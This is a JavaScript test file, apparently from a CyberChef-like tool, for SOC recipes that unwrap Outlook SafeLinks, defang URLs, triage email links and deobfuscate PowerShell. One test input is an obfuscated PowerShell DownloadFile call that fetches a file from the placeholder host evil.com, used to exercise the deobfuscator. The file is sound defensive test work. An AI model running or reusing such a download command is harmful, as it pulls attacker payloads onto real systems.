/**
 * Tests for the SOC recipes.
 *
 * @license Apache-2.0
 */
import TestRegister from "../../lib/TestRegister.mjs";

const SAFELINK = "https://eur01.safelinks.protection.outlook.com/?url=https%3A%2F%2Fevil.com%2Fa&data=05%7C02&reserved=0";

TestRegister.addTests([
    {
        name: "SOC: Unwrap Protected Links, then Defang URL",
        input: `Click ${SAFELINK}.`,
        expectedOutput: "Click hxxps[://]evil[.]com/a.",
        recipeConfig: [
            {op: "Unwrap Protected Links", args: []},
            {op: "Defang URL", args: [true, true, true, "Valid domains and full URLs"]}
        ]
    },
    {
        name: "SOC: Triage Email and Links without lookups",
        input: SAFELINK,
        expectedMatch: /evil\[\.\]com.*gui\/domain\/evil\.com.*Nothing was sent out/s,
        recipeConfig: [{op: "Triage Email and Links", args: [false, false, false, 25, ""]}]
    },
    {
        name: "SOC: Analyse Email Headers, no headers",
        input: "hello",
        expectedOutput: "No email headers found. Paste the full source of the email.",
        recipeConfig: [{op: "Analyse Email Headers", args: []}]
    },
    {
        name: "SOC: Deobfuscate PowerShell, then list its URLs",
        input: "$c.DownloadFile('ht'+'tp://evil.com/a','C:\\x')",
        expectedMatch: /<td[^>]*>hxxp\[:\/\/\]evil\[\.\]com\/a<\/td>/,
        recipeConfig: [
            {op: "Deobfuscate PowerShell", args: [false]},
            {op: "Triage Email and Links", args: [false, false, false, 25, ""]}
        ]
    }
]);
